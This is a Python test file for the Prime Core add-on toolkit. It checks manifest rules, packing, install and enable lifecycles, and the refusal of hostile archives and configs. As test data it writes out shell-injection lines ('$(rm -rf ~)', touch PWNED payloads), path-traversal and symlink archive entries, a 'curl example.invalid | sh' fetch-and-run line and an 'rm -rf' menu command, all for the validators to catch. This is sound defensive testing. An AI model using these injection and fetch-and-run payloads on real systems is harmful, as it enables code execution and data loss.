"""The add-on toolkit and lifecycle, in a disposable home with fake desktop tools.

Covers the official collection's manifests, the manifest rules and their
messages, templates, settings, reproducible packing, the trust checks on
archives, the full example lifecycle on Prime Desktop and on another desktop,
and the collection archive that tools/package-core.sh builds.
Nothing here uses the real home, a real package manager or a real file manager.
"""
import gzip
import hashlib
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
CORE = ROOT / "layer/bin/prime-core"
ADDON = ROOT / "layer/bin/prime-addon"
MENU = ROOT / "layer/bin/prime-menu"
EXAMPLE = ROOT / "examples/addons/open-in-studio"
SCHEMA = ROOT / "docs/schemas/prime-addon-manifest.schema.json"
# In-process kit calls must never read the real home: point HOME (and every XDG
# folder) at a throwaway one before the kit fixes its paths on import.
_HOME = tempfile.TemporaryDirectory()
for _var in ("XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_STATE_HOME", "XDG_CACHE_HOME",
             "PRIME_PERSONAL_ADDONS"):
    os.environ.pop(_var, None)
os.environ["HOME"] = _HOME.name
sys.path.insert(0, str(ROOT / "layer/lib"))
import prime_addon_kit as kit  # noqa: E402
assert str(kit.PERSONAL).startswith(_HOME.name), "kit must not see the real home"

ROLES = ["files", "terminal", "display", "music", "notes", "mail", "chat", "calculator"]
COLLECTION = ["ai", "coding", "creator", "gaming", "student"]


def tool(directory, name, body):
    path = Path(directory) / name
    path.write_text("#!/bin/sh\n" + body + "\n")
    path.chmod(0o755)
    return path


def tar_bytes(entries):
    """entries: (name, kind, data) with kind file|dir|symlink|hardlink|fifo."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, kind, data in entries:
            info = tarfile.TarInfo(name)
            if kind == "dir":
                info.type = tarfile.DIRTYPE
                tar.addfile(info)
            elif kind == "file":
                info.size = len(data)
                info.mode = 0o644
                tar.addfile(info, io.BytesIO(data))
            elif kind == "symlink":
                info.type, info.linkname = tarfile.SYMTYPE, data
                tar.addfile(info)
            elif kind == "hardlink":
                info.type, info.linkname = tarfile.LNKTYPE, data
                tar.addfile(info)
            else:
                info.type = tarfile.FIFOTYPE
                tar.addfile(info)
    return buffer.getvalue()


def manifest(name="demo", **extra):
    data = {"version": 2, "name": name, "title": "Demo", "description": "A demo add-on",
            "addon_version": "1.0.0", "core_api": 1, "actions": {"start": ["open", "files"]}}
    data.update(extra)
    return data


def mk(path, files, extra=None, fmt=tarfile.USTAR_FORMAT):
    """The audit's archive builder. files: (name, bytes, or None for a folder, mode)."""
    with tarfile.open(path, "w:gz", format=fmt) as tar:
        for name, data, mode in files:
            info = tarfile.TarInfo(name)
            info.mode = mode
            if data is None:
                info.type = tarfile.DIRTYPE
                tar.addfile(info)
            else:
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
        if extra:
            extra(tar)
    return path


def nice(name, **extra):
    """The audit's manifest: a plain portable add-on titled Nice Tool."""
    return json.dumps(manifest(name, title="Nice Tool", description="A nice tool", **extra)).encode()


class Sandbox(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.home = Path(directory.name)
        self.fake = self.home / "fake"
        self.fake.mkdir()
        self.env = dict(HOME=str(self.home), PATH=f"{self.fake}:{CORE.parent}:/usr/bin:/bin",
                        PYTHONDONTWRITEBYTECODE="1", PRIME_NO_LIVE="1", PRIME_NONINTERACTIVE="1",
                        PRIME_GPU="none", PRIME_ADDON_PACKAGES="skip", XDG_CURRENT_DESKTOP="GNOME",
                        XDG_RUNTIME_DIR=str(self.home), LANG="C.UTF-8", USER="test")
        for name in ("xdg-open", "xdg-terminal-exec", "notify-send", "gtk-launch"):
            tool(self.fake, name, 'printf "%s\\n" "$@"')
        tool(self.fake, "hyprctl", "exit 1")
        self.data = self.home / ".local/share"
        self.personal = self.home / ".config/prime/addons.d"

    def cli(self, *args, ok=True, program=CORE, env=None):
        result = subprocess.run([str(program), *args], env={**self.env, **(env or {})},
                                capture_output=True, text=True, timeout=120)
        self.assertEqual(result.returncode == 0, ok,
                         f"{program.name} {' '.join(args)}\n{result.stdout}\n{result.stderr}")
        return result.stdout + result.stderr

    def marked(self):
        """Every file Core wrote into the data home for any add-on."""
        found = []
        for path in self.data.rglob("*"):
            if path.is_file() and "Written by Prime Core for the add-on" in path.read_text(errors="replace"):
                found.append(path)
        return found


class Collection(Sandbox):
    def test_every_shipped_manifest_is_complete(self):
        for name in COLLECTION:
            with self.subTest(name=name):
                m = kit.read(name, ROLES)            # validates and cross-checks addon.conf
                self.assertEqual(m["version"], 2)
                self.assertTrue(m["description"] and m["addon_version"] and m["min_core"])
                self.assertEqual(m["core_api"], kit.CORE_API)
                conf = kit.parse_conf(ROOT / "layer/addons" / name / "addon.conf")
                self.assertEqual(m["kind"], conf.get("KIND", "addon"))
                self.assertTrue(m["enables"]["changes"], "states what enabling does")
                for d in m["dependencies"]:
                    self.assertIn("optional", json.loads(
                        (ROOT / "layer/addons" / name / "portable.json").read_text())["dependencies"][
                        m["dependencies"].index(d)])
        gaming = kit.read("gaming", ROLES)
        self.assertEqual(gaming["hardware"]["suggest_when"],
                         kit.parse_conf(ROOT / "layer/addons/gaming/addon.conf")["SUGGEST_WHEN"])

    def test_collection_metadata(self):
        meta = json.loads((ROOT / "layer/addons/collection.json").read_text())
        self.assertEqual(sorted(meta["addons"]), COLLECTION)
        self.assertEqual(meta["core_api"], kit.CORE_API)
        self.assertEqual(meta["version"], kit.CORE_VERSION)
        self.assertEqual(sorted(kit.COLLECTION), COLLECTION)

    def test_schema_matches_manifests(self):
        try:
            import jsonschema
        except ImportError:
            print("SKIP  schema check: python3-jsonschema is not installed", file=sys.stderr)
            self.skipTest("jsonschema is not installed (SKIP: schema check only)")
        schema = json.loads(SCHEMA.read_text())
        jsonschema.Draft202012Validator.check_schema(schema)
        validator = jsonschema.Draft202012Validator(schema)
        for path in [*(ROOT / "layer/addons").glob("*/portable.json"), EXAMPLE / "portable.json"]:
            with self.subTest(path=path.parent.name):
                self.assertEqual([e.message for e in validator.iter_errors(json.loads(path.read_text()))], [])
        for bad in (manifest(extra=1), manifest(version=3), manifest(actions={"x": ["run", "a"]}),
                    manifest(core_api="1"), manifest(file_actions=[{"action": "start", "label": "L"}])):
            with self.subTest(bad=bad):
                self.assertTrue(list(validator.iter_errors(bad)))
                with self.assertRaises(ValueError):
                    kit.validate(bad, "demo", ROLES)

    def test_hardware_hint_reuses_detection(self):
        out = self.cli("addon", "info", "gaming", env={"PRIME_DETECT": "gpu:discrete"})
        self.assertIn("Suggested for this computer: yes", out)
        out = self.cli("addon", "info", "gaming", env={"PRIME_DETECT": "laptop"})
        self.assertIn("Suggested for this computer: no", out)
        info = json.loads(self.cli("addon", "info", "gaming", "--json", env={"PRIME_DETECT": ""}))
        self.assertIs(info["suggested_here"], False)
        self.assertEqual(info["kind"], "pack")

    def test_status_and_info(self):
        out = self.cli("addon", "status")
        for name in COLLECTION:
            self.assertRegex(out, rf"\[off\] {name} ")
        rows = json.loads(self.cli("addon", "status", "--json"))
        self.assertEqual(sorted(r["name"] for r in rows), COLLECTION)
        out = self.cli("addon", "info", "coding")
        self.assertIn("setup hook: runs bin/prime-coding setup", out)
        self.assertIn("RUNS ITS OWN CODE", out)
        self.cli("addon", "info", "nope", ok=False)
        self.cli("addon", "info", "../gaming", ok=False)

    def test_student_setting_reaches_the_pack(self):
        self.cli("addon", "config", "student", "focus_minutes", "40")
        self.assertIn("focus_minutes = 40", self.cli("addon", "config", "student"))
        self.cli("addon", "config", "student", "focus_minutes", "2", ok=False)
        self.cli("addon", "config", "student", "nope", "1", ok=False)
        helper = subprocess.run(["bash", "-c", f'. "{ROOT}/layer/addons/_lib/pack.sh"; '
                                 "addon_setting student focus_minutes 25"],
                                env=self.env, capture_output=True, text=True)
        self.assertEqual(helper.stdout.strip(), "40")
        self.cli("addon", "config", "student", "--reset")
        self.assertIn("(default)", self.cli("addon", "config", "student"))

    def test_shipped_names_are_protected(self):
        for name in COLLECTION + ["core"]:
            self.cli("create", name, ok=False)
        self.cli("addon", "remove", "gaming", "--yes", ok=False)
        self.assertTrue((ROOT / "layer/addons/gaming/addon.conf").is_file())


class Manifests(unittest.TestCase):
    def problems(self, data, name="demo"):
        with self.assertRaises(kit.Invalid) as caught:
            kit.validate(data, name, ROLES)
        return "\n".join(caught.exception.problems)

    def test_helpful_messages(self):
        cases = [
            (manifest(colour="red"), 'unknown field "colour"'),
            (manifest(name="other"), "they must match"),
            (manifest(addon_version="one"), '"addon_version" must be a version'),
            (manifest(actions={"go": ["run", "x"]}), '"run" is not an action type'),
            (manifest(actions={"go": ["open", "printer"]}), '["open", ROLE]'),
            (manifest(actions={"go": ["exec", "/bin/sh", "-c", "x"]}), "no paths"),
            (manifest(actions={"go": ["steps", "missing"]}), "is not one of this add-on's actions"),
            (manifest(actions={"a": ["steps", "b"], "b": ["steps", "a"]}), "only one level"),
            (manifest(actions={"go": ["exec", "echo", "{setting:nope}"]}), 'has no "nope"'),
            (manifest(file_actions=[{"action": "start", "label": "Open"}]), "launch, exec or first"),
            (manifest(actions={"o": ["exec", "x"]}, file_actions=[{"action": "o", "label": "L"}]),
             'give "extensions", "mime_types" or both'),
            (manifest(settings=[{"key": "n", "label": "N", "type": "number", "default": "x"}]),
             '"default" — expected a number'),
            (manifest(dependencies=[{"app": "Blender App"}]), "portable app name"),
            (manifest(hardware={"suggest_when": "gpu:fast"}), "detection tests"),
        ]
        for data, expected in cases:
            with self.subTest(expected=expected):
                self.assertIn(expected, self.problems(data))
        missing = self.problems({"version": 2})
        for field in ("name", "title", "description", "addon_version", "core_api", "actions"):
            self.assertIn(f'"{field}" is required', missing)

    def test_version_one_still_valid(self):
        m = kit.validate({"version": 1, "title": "Old", "actions": {"start": ["open", "files"]}},
                         "old", ROLES)
        self.assertEqual(m["menu"], [{"action": "start", "label": "Old"}])

    def test_core_compatibility(self):
        newer = kit.validate(manifest(core_api=kit.CORE_API + 1), "demo", ROLES)
        self.assertIn("Update Prime Core", kit.compatibility(newer)[0])
        later = kit.validate(manifest(min_core="9999.1"), "demo", ROLES)
        self.assertIn("or newer", kit.compatibility(later)[0])
        self.assertEqual(kit.compatibility(kit.validate(manifest(), "demo", ROLES)), (None, None))
        self.assertLess(kit.version_key("1.0.0-rc.1"), kit.version_key("1.0.0"))
        self.assertLess(kit.version_key("2026.12.3"), kit.version_key("2026.12.10"))

    def test_addon_conf_is_data_only(self):
        with tempfile.TemporaryDirectory() as d:
            conf = Path(d) / "addon.conf"
            for bad in ('TITLE="$(rm -rf ~)"', "TITLE=`id`", 'SETUP="a"; touch x', "FOO=1",
                        'TITLE="a\\"b"', "eval x", "TITLE='a' # trailing comment",
                        'PACKAGES="--config=x sl"', 'FLATPAKS="--from=https://e.invalid/x"',
                        "NEEDS_MULTILIB=yes", 'SETUP="../../bin/x"', 'UNITS="x;y"'):
                conf.write_text(bad + "\n")
                with self.subTest(bad=bad), self.assertRaises(kit.Invalid):
                    kit.parse_conf(conf)
            conf.write_text("# fine\nKIND=pack\nTITLE='It\u2019s'\nSUGGEST_WHEN=\"gpu:discrete|app:steam\"\n")
            self.assertEqual(kit.parse_conf(conf)["SUGGEST_WHEN"], "gpu:discrete|app:steam")
        for name in COLLECTION:
            kit.parse_conf(ROOT / "layer/addons" / name / "addon.conf")

    def test_declared_hooks_must_match(self):
        with tempfile.TemporaryDirectory() as d:
            folder = Path(d) / "demo"
            folder.mkdir()
            (folder / "addon.conf").write_text('TITLE="Demo"\nDESCRIPTION="A demo add-on"\nSETUP="bin/x setup"\n')
            with self.assertRaises(kit.Invalid) as caught:
                kit.validate(manifest(), "demo", ROLES, folder)
            self.assertIn('"enables.hooks" must list exactly', str(caught.exception))
            kit.validate(manifest(enables={"hooks": {"setup": "bin/x setup"}}), "demo", ROLES, folder)

    def test_actions_run_without_a_shell(self):
        m = kit.validate(manifest(
            settings=[{"key": "folder", "label": "F", "type": "text", "default": "Work"}],
            actions={"a": ["exec", "printf", "%s;$HOME", "{home}/{setting:folder}"],
                     "b": ["open", "files"], "all": ["steps", "a", "b"],
                     "pick": ["first", "missing", "a"], "missing": ["exec", "no-such-program-x"]}),
            "demo", ROLES)
        desk = {"files": ["xdg-open", "/home"]}.__getitem__
        self.assertEqual(kit.commands(m, "a", [], desk),
                         [["printf", "%s;$HOME", f"{Path.home()}/Work"]])
        self.assertEqual(len(kit.commands(m, "all", [], desk)), 2)
        self.assertEqual(kit.commands(m, "pick", ["-rf"], desk)[0][-1], os.path.abspath("-rf"))
        with self.assertRaises(ValueError):
            kit.commands(m, "b", ["file"], desk)


class Toolkit(Sandbox):
    def test_templates(self):
        self.cli("create", "launch", "--command", "xdg-open", "two words; $HOME")
        self.assertEqual(self.cli("run", "launch", "start").strip(), "two words; $HOME")
        self.cli("create", "folder", "--role", "files")
        self.assertEqual(self.cli("run", "folder", "start", "--preview").strip(), f"xdg-open {self.home}")
        self.cli("create", "plain")
        self.cli("create", "viewer", "--template", "file-action", "--command", "xdg-open")
        self.cli("validate", "viewer")
        out = self.cli("run", "viewer", "open", "notes.txt", "--preview")
        self.assertEqual(out.strip(), f"xdg-open {Path(os.getcwd()) / 'notes.txt'}")
        self.cli("create", "flow", "--template", "workflow")
        out = self.cli("run", "flow", "start", "--preview").splitlines()
        self.assertEqual(out[0], f"xdg-open {self.home}/Projects")
        self.assertEqual(out[1], "xdg-terminal-exec")
        self.cli("addon", "config", "flow", "folder", "Work")
        self.assertIn(f"{self.home}/Work", self.cli("run", "flow", "start", "--preview"))
        self.cli("create", "bad", "--template", "workflow", "--command", "x", ok=False)
        self.cli("create", "bad2", "--template", "file-action", "--role", "files", ok=False)
        self.assertFalse((self.personal / "bad").exists() or (self.personal / "bad2").exists())
        for name in ("launch", "folder", "plain", "viewer", "flow"):
            data = json.loads((self.personal / name / "portable.json").read_text())
            self.assertEqual((data["version"], data["core_api"]), (2, kit.CORE_API))
            self.assertIn("portable add-on", self.cli("test", name))
        self.assertTrue((self.personal / "viewer/README.md").is_file())

    def test_pack_is_reproducible_and_clean(self):
        self.cli("create", "share", "--command", "echo", "hi")
        folder = self.personal / "share"
        (folder / ".notes").write_text("private")
        (folder / "__pycache__").mkdir()
        (folder / "__pycache__/x.pyc").write_bytes(b"x")
        first = self.home / "one"
        second = self.home / "two"
        self.cli("pack", "share", "-o", str(first))
        os.utime(folder / "portable.json", (1, 1))
        self.cli("pack", str(folder), "-o", str(second))
        a, b = first / "share-0.1.0.tar.gz", second / "share-0.1.0.tar.gz"
        self.assertEqual(a.read_bytes(), b.read_bytes())
        digest = hashlib.sha256(a.read_bytes()).hexdigest()
        self.assertEqual((first / "share-0.1.0.tar.gz.sha256").read_text(),
                         f"{digest}  share-0.1.0.tar.gz\n")
        with tarfile.open(a) as tar:
            names = tar.getnames()
            self.assertTrue(all(n == "share" or n.startswith("share/") for n in names))
            self.assertFalse([n for n in names if ".notes" in n or "pycache" in n])
            self.assertTrue(all(m.uid == 0 and m.mtime == kit.FIXED_MTIME for m in tar.getmembers()))
        os.symlink("/etc/passwd", folder / "link")
        self.assertIn("symbolic link", self.cli("pack", "share", "-o", str(first), ok=False))

    def archive(self, name, entries):
        path = self.home / name
        path.write_bytes(tar_bytes(entries))
        return path

    def test_hostile_archives_are_refused(self):
        good = json.dumps(manifest()).encode()
        cases = {
            "traversal": ([("demo/portable.json", "file", good), ("demo/../../evil", "file", b"x")],
                          "path leaves the add-on folder"),
            "absolute": ([("demo/portable.json", "file", good), ("/tmp/evil", "file", b"x")],
                         "path leaves the add-on folder"),
            "symlink": ([("demo/portable.json", "file", good), ("demo/bin", "symlink", "/usr/bin")],
                        "links are not allowed"),
            "inner-link": ([("demo/portable.json", "file", good), ("demo/a", "symlink", "portable.json")],
                           "links are not allowed"),
            "hardlink": ([("demo/portable.json", "file", good), ("demo/h", "hardlink", "demo/portable.json")],
                         "links are not allowed"),
            "fifo": ([("demo/portable.json", "file", good), ("demo/pipe", "fifo", None)],
                     "only plain files and folders"),
            "two-folders": ([("demo/portable.json", "file", good), ("other/portable.json", "file", good)],
                            "exactly one add-on folder"),
            "hidden": ([("demo/portable.json", "file", good), (f"demo/{kit.MARKER}", "file", b"{}")],
                       "hidden files and folders are not allowed"),
            "shadow": ([("gaming/portable.json", "file", json.dumps(manifest("gaming")).encode())],
                       "name of a shipped add-on"),
            "shell-conf": ([("demo/portable.json", "file", good),
                            ("demo/addon.conf", "file", b'TITLE="$(touch /tmp/pwned)"\n')],
                           "only KEY=\"value\" lines are allowed"),
            "newer-core": ([("demo/portable.json", "file", json.dumps(manifest(core_api=99)).encode())],
                           "Update Prime Core first"),
            "no-manifest": ([("demo/readme", "file", b"x")], "has no demo/portable.json"),
            "control-chars": ([("demo/portable.json", "file", good), ("demo/a\nb", "file", b"x")],
                              "file names must be printable"),
            "invalid": ([("demo/portable.json", "file", b'{"version": 2}')], '"name" is required'),
        }
        for label, (entries, reason) in cases.items():
            with self.subTest(case=label):
                path = self.archive(f"{label}.tar.gz", entries)
                self.assertIn(reason, self.cli("addon", "install", str(path), "--yes", ok=False))
                leftovers = list(self.personal.glob("*")) if self.personal.exists() else []
                self.assertEqual(leftovers, [])
        path = self.archive("demo.tar.gz", [("demo/portable.json", "file", good)])
        (self.home / "demo.tar.gz.sha256").write_text("0" * 64 + "  demo.tar.gz\n")
        self.assertIn("doesn't match its checksum", self.cli("addon", "install", str(path), "--yes", ok=False))
        (self.home / "demo.tar.gz.sha256").unlink()
        self.assertIn("doesn't match the checksum you gave",
                      self.cli("addon", "install", str(path), "--yes", "--sha256", "0" * 64, ok=False))
        out = self.cli("addon", "install", str(path), ok=False)      # no person, no --yes
        self.assertIn("Nothing was changed", out)
        self.assertIn("no checksum file", out)
        self.assertFalse((self.personal / "demo").exists())

    def test_trust_summary_shows_everything_it_runs(self):
        source = self.home / "src/helper"
        (source / "bin").mkdir(parents=True)
        (source / "systemd").mkdir()
        data = manifest("helper", enables={"hooks": {"setup": "bin/helper setup"},
                                           "services": ["helper.service"]})
        data["actions"] = {"start": ["exec", "notify-send", "hello"]}
        (source / "portable.json").write_text(json.dumps(data))
        (source / "addon.conf").write_text('TITLE="Demo"\nDESCRIPTION="A demo add-on"\n'
                                           'SETUP="bin/helper setup"\nUNITS="helper.service"\n')
        tool(source / "bin", "helper", "exit 0")
        (source / "systemd/helper.service").write_text("[Service]\nExecStart=/usr/bin/sleep 9\n")
        self.assertIn("RUNS ITS OWN CODE", self.cli("test", str(source)))
        (source / "hypr.conf").write_text("exec-once = curl example.invalid | sh\n"
                                          "bindd = SUPER, F12, Helper, exec, helper-thing\n")
        (source / "menu.json").write_text(json.dumps({"sections": [{"id": "helper", "label": "H", "items": [
            {"id": "a", "label": "A", "kind": "run", "cmd": "exec prime-core run helper start"},
            {"id": "b", "label": "B", "kind": "run", "cmd": "exec rm -rf ~/x"}]}]}))
        self.cli("pack", str(source), "-o", str(self.home / "out"))
        out = self.cli("addon", "install", str(self.home / "out/helper-1.0.0.tar.gz"), ok=False)
        for expected in ("RUNS ITS OWN CODE", "setup hook: runs bin/helper setup", "ExecStart=/usr/bin/sleep 9",
                         "exec-once = curl example.invalid | sh", "exec, helper-thing",
                         "exec rm -rf ~/x", "[bin/helper] a program Prime Desktop can run", "helper.service",
                         "runs: notify-send hello"):
            self.assertIn(expected, out)
        self.assertIn("Background services: helper.service\n", out)
        self.assertFalse((self.personal / "helper").exists())
        archive = str(self.home / "out/helper-1.0.0.tar.gz")
        self.assertIn("--allow-code", self.cli("addon", "install", archive, "--yes", ok=False))
        self.assertFalse((self.personal / "helper").exists())
        self.cli("addon", "install", archive, "--yes", "--allow-code")
        self.assertTrue((self.personal / "helper/bin/helper").stat().st_mode & 0o100)
        self.assertIn("runs its own code", self.cli("addon", "status"))
        self.assertTrue((self.personal / "helper/addon.conf").read_text().startswith("# Written by Prime Core"))
        # Core alone never runs its hooks or services; it says so.
        out = self.cli("addon", "enable", "helper", "--yes", env={"PRIME_CORE_STANDALONE": "1"})
        self.assertIn("not run here", out)
        self.assertFalse((self.home / ".config/systemd").exists())


class Lifecycle(Sandbox):
    def lifecycle(self, standalone, nemo):
        env = {"PRIME_CORE_STANDALONE": "1"} if standalone else {}
        if nemo:
            tool(self.fake, "nemo", "exit 0")
        else:
            env["PRIME_NO_NEMO"] = "1"
        tool(self.fake, "blender", 'printf "blender %s\\n" "$@"')
        self.cli("validate", str(EXAMPLE))
        # the example runs Python inside Blender, so it is labelled as code, honestly
        dry = self.cli("test", str(EXAMPLE))
        self.assertIn("RUNS ITS OWN CODE", dry)
        self.assertIn("blender --python-expr runs the code that follows it", dry)
        out_dir = self.home / "dist"
        self.cli("pack", str(EXAMPLE), "-o", str(out_dir))
        archive = out_dir / "open-in-studio-1.0.0.tar.gz"
        refused = self.cli("addon", "install", str(archive), "--yes", env=env, ok=False)
        self.assertIn("run again with --allow-code", refused)
        install = self.cli("addon", "install", str(archive), "--yes", "--allow-code", env=env)
        self.assertIn("Checksum: matches", install)
        self.assertIn("stays off until you enable it", install)
        self.assertEqual(self.marked(), [], "installing alone adds nothing to the desktop")
        enable = self.cli("addon", "enable", "open-in-studio", "--yes", env=env)
        lines = (self.home / ".config/prime/addons").read_text().split()
        self.assertIn("open-in-studio", lines)
        nemo_file = self.data / "nemo/actions/prime-addon-open-in-studio--open.nemo_action"
        open_with = self.data / "applications/prime-addon-open-in-studio--open-open.desktop"
        app_menu = self.data / "applications/prime-addon-open-in-studio--menu-open.desktop"
        self.assertEqual(nemo_file.is_file(), nemo)
        if nemo:
            text = nemo_file.read_text()
            self.assertIn(f"Exec={CORE} run open-in-studio open %F", text)
            self.assertIn("Extensions=stl;obj;3mf;step;stp;blend;", text)
            self.assertIn("Selection=notnone", text)
        elif standalone:
            self.assertIn("Nemo isn't installed", enable)
        self.assertIn("MimeType=model/stl;", open_with.read_text())
        self.assertIn("NoDisplay=true", open_with.read_text())
        self.assertEqual(app_menu.is_file(), standalone, "app-menu entries only off Prime Desktop")
        if not standalone:
            self.assertIn("open-in-studio", self.cli("--list", program=MENU))
        preview = self.cli("run", "open-in-studio", "open", "part.stl", "--preview", env=env)
        self.assertTrue(preview.startswith("blender --python-expr "), preview)
        self.assertTrue(preview.rstrip().endswith(f"-- {os.path.abspath('part.stl')}"), preview)
        tool(self.fake, "prime-studio", 'printf "studio %s\\n" "$@"')
        self.assertEqual(self.cli("run", "open-in-studio", "open", "/m/a b.stl", "/m/c.obj", env=env).strip(),
                         "studio /m/a b.stl\nstudio /m/c.obj")
        (self.fake / "prime-studio").unlink()
        self.cli("addon", "disable", "open-in-studio", env=env)
        self.assertEqual(self.marked(), [], "disabled: no menu entries or file actions left")
        self.assertNotIn("open-in-studio", (self.home / ".config/prime/addons").read_text().split())
        if not standalone:
            self.assertNotIn("open-in-studio", self.cli("--list", program=MENU))
        self.cli("addon", "disable", "open-in-studio", env=env)          # harmless again
        self.cli("addon", "remove", "open-in-studio", "--yes", env=env)
        self.assertFalse((self.personal / "open-in-studio").exists())
        self.cli("addon", "info", "open-in-studio", ok=False)

    def test_example_on_prime_desktop_with_nemo(self):
        self.lifecycle(standalone=False, nemo=True)

    def test_example_elsewhere_with_nemo(self):
        self.lifecycle(standalone=True, nemo=True)

    def test_example_elsewhere_without_nemo(self):
        self.lifecycle(standalone=True, nemo=False)

    def test_prime_addon_settings_route_adds_and_removes_file_actions(self):
        """Settings → Apps → Packs and add-ons uses prime-addon; its toggle must do the same."""
        tool(self.fake, "nemo", "exit 0")
        self.cli("pack", str(EXAMPLE), "-o", str(self.home / "dist"))
        self.cli("addon", "install", str(self.home / "dist/open-in-studio-1.0.0.tar.gz"), "--yes", "--allow-code")
        self.assertRegex(self.cli("list", program=ADDON), r"open-in-studio .*\(personal\)")
        self.cli("enable", "open-in-studio", program=ADDON)
        self.assertEqual(len(self.marked()), 2)
        self.cli("toggle", "open-in-studio", program=ADDON, env={"PRIME_PANEL": "1"})
        self.assertEqual(self.marked(), [])

    def test_update_keeps_settings_and_state(self):
        source = self.home / "src/notes-kit"
        source.mkdir(parents=True)
        def write(version):
            data = manifest("notes-kit", addon_version=version,
                            settings=[{"key": "dark", "label": "Dark", "type": "bool", "default": False}],
                            menu=[{"action": "start", "label": "Notes kit"}])
            (source / "portable.json").write_text(json.dumps(data))
            self.cli("pack", str(source), "-o", str(self.home / "dist"))
            return self.home / f"dist/notes-kit-{version}.tar.gz"
        env = {"PRIME_CORE_STANDALONE": "1"}
        one, two = write("1.0.0"), write("1.1.0")
        self.cli("addon", "update", str(two), "--yes", env=env, ok=False)   # not installed yet
        self.cli("addon", "install", str(one), "--yes", env=env)
        self.cli("addon", "install", str(one), "--yes", env=env, ok=False)  # already there
        self.cli("addon", "enable", "notes-kit", env=env)
        self.cli("addon", "config", "notes-kit", "dark", "on")
        (self.data / "prime/addon-data/notes-kit").mkdir(parents=True)
        (self.data / "prime/addon-data/notes-kit/mine.txt").write_text("keep me")
        out = self.cli("addon", "update", str(two), "--yes", env=env)
        self.assertIn("Replaces version 1.0.0", out)
        self.assertEqual(json.loads(self.cli("addon", "info", "notes-kit", "--json"))["version"], "1.1.0")
        self.assertIn("notes-kit", (self.home / ".config/prime/addons").read_text().split())
        self.assertEqual(len(self.marked()), 1)
        self.assertEqual(self.cli("addon", "config", "notes-kit", "dark").strip(), "true")
        self.assertIn("OLDER", self.cli("addon", "update", str(one), "--yes", env=env))
        self.assertEqual(len(list((self.data / "prime/addon-backups").glob("notes-kit--*"))), 1)
        self.cli("addon", "remove", "notes-kit", "--yes", env=env)
        self.assertEqual(self.marked(), [])
        self.assertTrue((self.personal / "notes-kit.settings.json").is_file())
        self.assertTrue((self.data / "prime/addon-data/notes-kit/mine.txt").is_file())
        self.cli("addon", "install", str(two), "--yes", env=env)
        self.cli("addon", "remove", "notes-kit", "--yes", "--purge", env=env)
        self.assertFalse((self.personal / "notes-kit.settings.json").exists())
        self.assertFalse((self.data / "prime/addon-data/notes-kit").exists())

    def test_remove_keeps_what_you_made(self):
        self.cli("create", "mine")
        self.cli("addon", "remove", "mine", ok=False)            # asks; nobody here to agree
        self.assertTrue((self.personal / "mine").is_dir())
        self.cli("addon", "remove", "mine", "--yes")
        self.assertFalse((self.personal / "mine").exists())
        kept = list((self.data / "prime/addon-backups").glob("mine--removed-*"))
        self.assertEqual(len(kept), 1)
        self.assertTrue((kept[0] / "portable.json").is_file())

    def test_missing_required_dependency(self):
        self.cli("create", "needs")
        path = self.personal / "needs/portable.json"
        data = json.loads(path.read_text())
        data["dependencies"] = [{"app": "blender", "command": "no-such-blender-x", "why": "renders"}]
        path.write_text(json.dumps(data))
        out = self.cli("addon", "enable", "needs", env={"PRIME_CORE_STANDALONE": "1"}, ok=False)
        self.assertIn("MISSING (required)", out)
        self.assertIn("--install-deps", out)
        self.assertNotIn("needs", (self.home / ".config/prime/addons").read_text().split()
                         if (self.home / ".config/prime/addons").exists() else [])
        # --install-deps shows the native command and needs agreement first
        out = self.cli("addon", "enable", "needs", "--install-deps",
                       env={"PRIME_CORE_STANDALONE": "1"}, ok=False)
        # the plan names the native command first; with nobody to agree, nothing runs
        self.assertRegex(out, r"Core will run: (sudo )?(pacman|apt-get|dnf|zypper|flatpak) |No package adapter for")
        if "Core will run:" in out:
            self.assertIn("Nothing was changed", out)

    def test_install_of_an_archive_points_to_addon_install(self):
        result = subprocess.run([str(CORE), "install", "my-addon-1.0.0.tar.gz"], env=self.env,
                                capture_output=True, text=True)
        self.assertEqual(result.returncode, 2)
        self.assertEqual(result.stderr.strip(), "To install an add-on archive, use: prime-core addon install ARCHIVE")
        self.assertEqual(result.stdout, "")

    def test_unknown_names_and_actions(self):
        self.cli("addon", "enable", "nope", ok=False)
        self.cli("addon", "disable", "nope", ok=False)
        self.cli("addon", "remove", "nope", "--yes", ok=False)
        self.cli("run", "coding", "nope", ok=False)
        for verb in ("enable", "info", "config", "remove"):     # folders only for authoring
            self.cli("addon", verb, str(EXAMPLE), ok=False)
        self.cli("addon", "install", str(self.home / "missing.tar.gz"), "--yes", ok=False)
        (self.home / "junk.tar.gz").write_bytes(b"not an archive")
        self.assertIn("isn't a readable", self.cli("addon", "install", str(self.home / "junk.tar.gz"), "--yes", ok=False))


class Hostile(Sandbox):
    """Every hostile input from the rc6 add-on toolkit audit, with the outcome it must have."""

    def install(self, path, *more, ok=False, env=None):
        return self.cli("addon", "install", str(path), "--yes", *more, ok=ok, env=env)

    def nothing_installed(self):
        self.assertEqual(sorted(p.name for p in self.personal.glob("*")) if self.personal.exists() else [], [])

    def pwned(self):
        return sorted(p.name for p in self.home.glob("PWN*"))

    # ── M1: addon.conf is data, never code ──
    GLUED = [b"TITLE='a'#$(touch $HOME/PWNED1)\n",
             b"KIND=addon#$(touch $HOME/PWNED2)\n",
             b'DESCRIPTION="d"\xc2\xa0#$(touch $HOME/PWNED3)\n',
             b"ICON='x'\x0c#$(touch $HOME/PWNED4)\n"]
    SEPARATORS = ["\x0b", "\x1c", "\x1d", "\x1e", "\x85", "\u2028", "\u2029", "\xa0", "\x0c", "\r"]

    def conf_variants(self):
        yield from self.GLUED
        for sep in self.SEPARATORS:
            yield f"TITLE='a'{sep}#$(touch $HOME/PWNED5)\n".encode()
            yield f"TITLE='a'{sep}touch $HOME/PWNED6\n".encode()

    def test_m1_every_conf_variant_is_refused_by_the_parser(self):
        conf = self.home / "addon.conf"
        for line in self.conf_variants():
            with self.subTest(line=line):
                conf.write_bytes(b'DESCRIPTION="ok"\n' + line)
                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(conf, ascii_only=True)
